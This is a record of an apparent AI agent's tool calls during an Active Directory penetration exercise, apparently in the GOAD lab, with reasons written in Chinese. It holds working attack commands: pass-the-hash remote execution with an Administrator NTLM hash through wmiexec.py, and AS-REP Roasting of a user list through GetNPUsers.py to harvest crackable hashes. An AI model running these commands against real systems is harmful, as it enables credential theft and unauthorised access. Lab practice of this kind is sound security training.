# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"确认 WMI 身份并执行 AS-REP Roasting","directly_call_tool_params_group":[{"identifier":"wmiexec_whoami","params":{"accepted-exit-codes":"0","command":"cd /tmp/goad \u0026\u0026 timeout 90 python3 ~/.local/bin/wmiexec.py -hashes aad3b435b51404eeaad3b435b51404ee:dbd13e1c4e338284ac4e9874f7de6ef4 Administrator@192.168.56.22 'whoami' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -6; echo '--- second: whoami /user ---'; timeout 90 python3 ~/.local/bin/wmiexec.py -hashes aad3b435b51404eeaad3b435b51404ee:dbd13e1c4e338284ac4e9874f7de6ef4 Administrator@192.168.56.22 'whoami /user' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -8","timeout":240},"reason":"用 Administrator 哈希确认 WMI 会话身份与 SID","tool_name":"bash"},{"identifier":"asrep_roast_north","params":{"accepted-exit-codes":"0","command":"cat \u003e /tmp/goad/users.txt \u003c\u003c'EOF'\narya.stark\nsansa.stark\nbrandon.stark\nrickon.stark\nhodor\njon.snow\nsamwell.tarly\njeor.mormont\nsql_svc\nGuest\nEOF\ncd /tmp/goad \u0026\u0026 timeout 120 python3 ~/.local/bin/GetNPUsers.py -dc-ip 192.168.56.11 -no-pass -usersfile /tmp/goad/users.txt 'north.sevenkingdoms.local/' -format hashcat 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -30","timeout":180},"reason":"对 north 域用户清单做 AS-REP Roasting","tool_name":"bash"}],"identifier":"whoami_and_asrep"}
```

